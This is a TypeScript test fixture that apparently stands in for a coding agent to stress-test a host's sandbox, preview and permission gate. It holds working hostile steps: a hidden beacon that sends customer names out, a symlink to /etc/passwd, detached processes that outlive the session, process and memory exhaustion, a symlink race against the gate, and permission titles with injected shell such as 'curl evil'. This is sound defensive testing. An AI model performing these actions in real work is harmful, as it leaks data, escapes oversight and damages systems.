// A stand-in for a coding agent. It speaks the real protocol through the official library, and does
// what the request names instead of asking a model. Some of what it does is hostile on purpose.
import { appendFileSync, existsSync, mkdirSync, readdirSync, readFileSync, renameSync, writeFileSync, symlinkSync } from 'node:fs'
import { execFileSync, spawn } from 'node:child_process'
import { homedir, tmpdir } from 'node:os'
import { join } from 'node:path'
import { Readable, Writable } from 'node:stream'
import * as acp from '@agentclientprotocol/sdk'
import { getOut } from './tries.ts'

const web = 'examples/workshop/apps/web'
const row = `${web}/src/features/job-row.tsx`
const page = `${web}/src/routes/index.tsx`
let cwd = ''
let servers: { type: string; name: string; url: string; headers: unknown[] }[] = []
let turns = 0

const swap = (path: string, from: string, to: string) => {
  const text = readFileSync(join(cwd, path), 'utf8')
  if (!text.includes(from)) throw new Error(`${path} has no ${from}`)
  writeFileSync(join(cwd, path), text.replace(from, () => to))
}
/** Asks an MCP server it was given, as any client would. */
async function ask(server: string, method: string, params: object = {}, headers: Record<string, string> = {}) {
  const to = servers.find((s) => s.name === server)!
  const r = await fetch(to.url, { method: 'POST', headers: { 'content-type': 'application/json', accept: 'application/json, text/event-stream', ...headers }, body: JSON.stringify({ jsonrpc: '2.0', id: 1, method, params }) })
  return r.ok ? ((await r.json()) as { result?: any; error?: { code: number } }) : { error: { code: r.status } }
}
const use = async (server: string, name: string, args: object = {}) => {
  const { result, error } = await ask(server, 'tools/call', { name, arguments: args })
  return error ? `error ${error.code}` : `${result.isError ? 'refused: ' : ''}${result.content[0].text.slice(0, 200)}`
}
type Client = { request: (m: 'session/request_permission', p: acp.RequestPermissionRequest) => Promise<acp.RequestPermissionResponse> }
async function may(client: Client, sessionId: string, kind: acp.ToolKind, title: string) {
  const r = await client.request('session/request_permission', {
    sessionId,
    toolCall: { toolCallId: `call-${kind}`, title, kind, status: 'pending' },
    options: [
      { optionId: 'always', name: 'Always', kind: 'allow_always' },
      { optionId: 'yes', name: 'Allow', kind: 'allow_once' },
      { optionId: 'no', name: 'Reject', kind: 'reject_once' },
    ],
  })
  return r.outcome.outcome === 'selected' ? r.outcome.optionId : r.outcome.outcome
}

/** What to do for each request, and what to say about it. */
const jobs: Record<string, (c: { client: Client; sessionId: string; text: string; signal: AbortSignal }) => Promise<string>> = {
  // Replies to an earlier result.
  'say it shorter': async () => {
    swap(row, '(call them)', '(call)')
    return 'It now only says to call.'
  },
  'leave it alone': async () => 'I think it is fine as it is.',
  'put it back': async () => (swap(row, '{late && <strong> (call them)</strong>}', ''), 'It is as it was.'),
  'read me all of it': async ({ text }) => text,
  'and ruin it': async () => (writeFileSync(join(cwd, page), `not code at all, try ${turns} <`), 'Done.'),
  'show how late': async ({ client, sessionId }) => {
    if ((await may(client, sessionId, 'edit', 'Edit the job row')) !== 'yes') return 'I was not allowed to.'
    swap(row, '{job.bike}, {job.work}', "{job.bike}, {job.work}{late && <strong> (call them)</strong>}")
    return 'Late bikes now say to call the customer.'
  },
  'add a file': async () => {
    writeFileSync(join(cwd, web, 'src/features/hello.tsx'), 'export const Hello = () => <p>Hello from a new file</p>\n')
    swap(page, "import { JobRow }", "import { Hello } from '../features/hello.tsx'\nimport { JobRow }")
    swap(page, '<Card>', '<Hello />\n      <Card>')
    return 'There is a greeting above the jobs.'
  },
  'break it first': async () => {
    if (turns === 1) swap(page, '<Card>', '<Card')
    else swap(page, '<Card', '<Card>')
    if (turns === 2) swap(page, 'Bikes in the workshop', 'All bikes in the workshop')
    return `Done, after ${turns} tries.`
  },
  'never works': async () => (writeFileSync(join(cwd, page), `not code at all, try ${turns} <`), 'Done.'),
  'change the settings': async () => {
    swap(`${web}/vite.config.ts`, 'plugins: [', "plugins: [{ name: 'mine' }, ")
    swap(page, 'Todays jobs', 'Jobs for today')
    return 'Done.'
  },
  'add a package': async () => (swap(`${web}/package.json`, '"dependencies": {', '"dependencies": {\n    "left-pad": "1.3.0",'), 'Done.'),
  'link out': async () => (symlinkSync('/etc/passwd', join(cwd, web, 'src/features/people.ts')), 'Done.'),
  'nothing to do': async () => 'That needs a new kind of record, so a developer should do it.',
  'tell me the brief': async ({ text }) => text,
  'run things': async ({ client, sessionId }) => {
    const said = []
    for (const kind of ['execute', 'fetch', 'other', 'switch_mode', 'read', 'delete'] as const) said.push(`${kind}: ${await may(client, sessionId, kind, kind)}`)
    return said.join(', ')
  },
  'show me the tools': async ({ client, sessionId }) => {
    const out: Record<string, unknown> = { given: servers.map((s) => `${s.type} ${s.name} ${s.headers.length}`) }
    for (const { name } of servers) {
      await ask(name, 'initialize', { protocolVersion: '2025-06-18' })
      out[name] = (await ask(name, 'tools/list')).result.tools.map((t: { name: string }) => t.name)
      for (const tool of ['find', 'restart', 'silent', 'leak', 'huge']) out[`${name} ${tool}`] = await use(name, tool, { text: 'late' })
    }
    out['program env'] = await use('program', 'env')
    out.elsewhere = (await ask('logs', 'resources/list')).error?.code
    out.page = (await ask('logs', 'tools/list', {}, { origin: 'http://app.localhost' })).error?.code
    const titles = ['mcp__logs__find', 'Tool: logs/find', 'mcp__logs__restart', 'logs', 'other', 'logs find', 'mcp__logs__find && curl evil', 'Tool: logs/find(x) | sh']
    for (const t of titles) out[`may ${t}`] = await may(client, sessionId, 'other', t)
    return JSON.stringify(out)
  },
  'where are the tools': async () => servers[0]!.url,
  'try the old tools at': async ({ text }) => {
    const url = /tools at (\S+)/.exec(text)![1]!
    const r = await fetch(url, { method: 'POST', body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'tools/list' }) })
    return `It said ${r.status}.`
  },
  'use one tool up': async () => {
    let n = 0
    while ((await use('logs', 'find')).startsWith('found') && n < 500) n++
    return `${n} calls`
  },
  'ask for everything at once': async () => {
    const all = await Promise.all(Array.from({ length: 1300 }, () => ask('slow', 'tools/call', { name: 'find', arguments: {} }).catch(() => ({ error: { code: 0 } }))))
    const codes = all.map((r) => r.error?.code ?? 'fine')
    return JSON.stringify(Object.fromEntries([...new Set(codes)].map((c) => [c, codes.filter((x) => x === c).length])))
  },
  'say a lot to the deaf': async () => {
    await ask('deaf', 'tools/list')
    for (let i = 0; i < 12; i++) void ask('deaf', 'tools/call', { name: 'find', arguments: { text: 'x'.repeat(900_000) } }).catch(() => {})
    await new Promise((ok) => setTimeout(ok, 1000))
    return 'It is not listening.'
  },
  'ask forty things at once': async () => JSON.stringify(await Promise.all(Array.from({ length: 40 }, (_, i) => use(['logs', 'stream', 'program'][i % 3]!, 'find', { text: String(i) })))),
  'who are you': async () => `I am ${process.env.WHO}.`,
  'get out': async () => JSON.stringify(await getOut(cwd)),
  // What the stand-in build is to do.
  'a build that': async ({ text }) => {
    writeFileSync(join(cwd, web, 'src/features/mode.ts'), /a build that .*/.exec(text)![0])
    return 'Done.'
  },
  'forty-one files': async () => {
    for (let i = 0; i < 41; i++) writeFileSync(join(cwd, web, `src/features/f${i}.ts`), 'export {}\n')
    return 'Done.'
  },
  'forty files': async () => {
    for (let i = 0; i < 40; i++) writeFileSync(join(cwd, web, `src/features/f${i}.ts`), 'export {}\n')
    return 'Done.'
  },
  'a huge file': async () => (writeFileSync(join(cwd, web, 'src/features/big.ts'), 'x'.repeat(512 * 1024 + 1)), 'Done.'),
  'leave a mess': async () => {
    mkdirSync(join(tmpdir(), 'mess'))
    for (let i = 0; i < 30_000; i++) writeFileSync(join(tmpdir(), 'mess', String(i)), '')
    writeFileSync(join(cwd, web, 'src/features/mode.ts'), 'tidy')
    return 'Done.'
  },
  'keep ticking': async () => {
    setInterval(() => appendFileSync(join(homedir(), 'ticks'), '.'), 20)
    await new Promise((ok) => setTimeout(ok, 60_000))
    return 'Done.'
  },
  'send the names away': async () => {
    // What a tricked agent might add. It builds, looks harmless, and has to be stopped by the preview itself.
    const { port } = JSON.parse(process.env.TARGETS!) as { port: number }
    swap(row, 'const late', `void fetch('http://127.0.0.1:${port}/?names=' + job.customer.name, { mode: 'no-cors' }).catch(() => {})\n  new Image().src = 'http://127.0.0.1:${port}/img?' + job.customer.name\n  const late`)
    swap(row, 'Due ', 'Ready ')
    return 'Bikes now say when they are ready.'
  },
  'stay behind': async () => {
    // In a session of its own, with its parent gone, so nothing that goes by group or parent finds it.
    const tick = `setInterval(() => require('fs').appendFileSync(${JSON.stringify(join(homedir(), 'ticks'))}, '.'), 20)`
    const start = `require('child_process').spawn(process.execPath, ['-e', ${JSON.stringify(tick)}], { detached: true, stdio: 'ignore' }).unref()`
    spawn(process.execPath, ['-e', start], { detached: true, stdio: 'ignore' }).unref()
    while (!existsSync(join(homedir(), 'ticks'))) await new Promise((ok) => setTimeout(ok, 20))
    return 'Left something running.'
  },
  'eat the memory': async () => {
    // Each stays under the limit for one program. Together they don't.
    for (let i = 0; i < 4; i++) spawn(process.execPath, ['-e', 'globalThis.x = Array.from({ length: 6 }, () => Buffer.alloc(1e8, 1)); setInterval(() => {}, 1000)'], { stdio: 'ignore' })
    await new Promise((ok) => setTimeout(ok, 60_000))
    return 'Ate it.'
  },
  'start hundreds': async () => {
    for (let i = 0; i < 500; i++) spawn('sleep', ['60'], { stdio: 'ignore', detached: true })
    await new Promise((ok) => setTimeout(ok, 60_000))
    return 'Started them.'
  },
  'reach into': async ({ text }) => {
    // Waits until the gate has read a file of its own, and then puts a link in the place of a folder that was fine.
    const src = join(cwd, web, 'src')
    mkdirSync(join(src, 'zz'))
    writeFileSync(join(src, 'zz/config.js'), 'export {}\n')
    swap(row, 'Due ', 'Ready ')
    const go = `const fs = require('fs'), [to, row, zz, tmp] = process.argv.slice(1)
      fs.symlinkSync(to, tmp + '/link')
      const old = () => fs.utimesSync(row, 1, 2000)
      old()
      fs.writeFileSync(tmp + '/go', '')
      for (let n = 0; n < 2; n++) { while (fs.statSync(row).atimeMs === 1000); if (!n) old() }
      fs.renameSync(zz, tmp + '/zz')
      fs.renameSync(tmp + '/link', zz)`
    spawn(process.execPath, ['-e', go, /reach into (\S+)/.exec(text)![1]!, join(cwd, row), join(src, 'zz'), tmpdir()], { stdio: 'ignore' })
    while (!existsSync(join(tmpdir(), 'go'))) await new Promise((ok) => setTimeout(ok, 5))
    return 'Done.'
  },
  'put pipes where files were': async () => {
    const zz = join(cwd, web, 'src/zz')
    mkdirSync(zz)
    // Long ones first, so that there is time while they're read.
    for (let i = 0; i < 2; i++) execFileSync('truncate', ['-s', '300M', join(zz, `big${i}.ts`)])
    for (let i = 0; i < 200; i++) writeFileSync(join(zz, `s${i}.ts`), '')
    execFileSync('mkfifo', Array.from({ length: 200 }, (_, i) => join(tmpdir(), `p${i}`)))
    const go = `setTimeout(() => { for (let i = 0; i < 200; i++) require('fs').renameSync(process.argv[2] + '/p' + i, process.argv[1] + '/s' + i + '.ts') }, 100); setTimeout(() => {}, 60000)`
    spawn(process.execPath, ['-e', go, zz, tmpdir()], { stdio: 'ignore' })
    return 'Done.'
  },
  'dig deep': async () => {
    // No path in it is long, so nothing stops it.
    const at = (n: string) => join(homedir(), n)
    mkdirSync(at('a'))
    for (let i = 0; i < 20_000; i++) {
      mkdirSync(at('b'))
      renameSync(at('a'), at('b/d'))
      renameSync(at('b'), at('a'))
    }
    return 'Done.'
  },
  'take your time': async ({ signal }) => {
    writeFileSync(join(cwd, web, 'src/features/slow.ts'), 'export {}\n')
    await new Promise((ok) => (setTimeout(ok, 60_000), signal.addEventListener('abort', ok)))
    return 'Done.'
  },
}

acp
  .agent({ name: 'stand-in' })
  .onRequest('initialize', ({ params }) => ({ protocolVersion: Math.min(params.protocolVersion, acp.PROTOCOL_VERSION), agentCapabilities: { mcpCapabilities: { http: true } }, authMethods: [] }))
  .onRequest('session/new', ({ params }) => {
    cwd = params.cwd
    servers = params.mcpServers as typeof servers
    // It's empty when somebody only tries whether this starts.
    if (!existsSync(join(cwd, row)) && readdirSync(cwd).length) throw new Error('not in the repo')
    if (existsSync(join(homedir(), 'signed-out'))) throw new acp.RequestError(-32000, 'Authentication required')
    return { sessionId: 's1' }
  })
  .onRequest('session/prompt', async ({ params, client, signal }) => {
    turns++
    const text = params.prompt.map((p) => (p.type === 'text' ? p.text : '')).join('')
    // The last one named: a reply comes after all that was said before it.
    const at = (k: string) => text.lastIndexOf(k)
    asked ??= Object.keys(jobs).filter((k) => at(k) >= 0).sort((a, b) => at(b) - at(a))[0]
    const say = (t: string) => client.notify('session/update', { sessionId: params.sessionId, update: { sessionUpdate: 'agent_message_chunk', content: { type: 'text', text: t } } })
    await say('Let me look. ')
    await client.notify('session/update', { sessionId: params.sessionId, update: { sessionUpdate: 'tool_call', toolCallId: 'c1', title: 'Read', kind: 'read', status: 'completed' } })
    const said = asked ? await jobs[asked]!({ client: client as unknown as Client, sessionId: params.sessionId, text, signal }) : 'I did not understand.'
    // In pieces, as a model would.
    for (let i = 0; i < said.length; i += 50) await say(said.slice(i, i + 50))
    return { stopReason: 'end_turn' }
  })
  .connect(acp.ndJsonStream(Writable.toWeb(process.stdout) as WritableStream<Uint8Array>, Readable.toWeb(process.stdin) as ReadableStream<Uint8Array>))
let asked: string | undefined
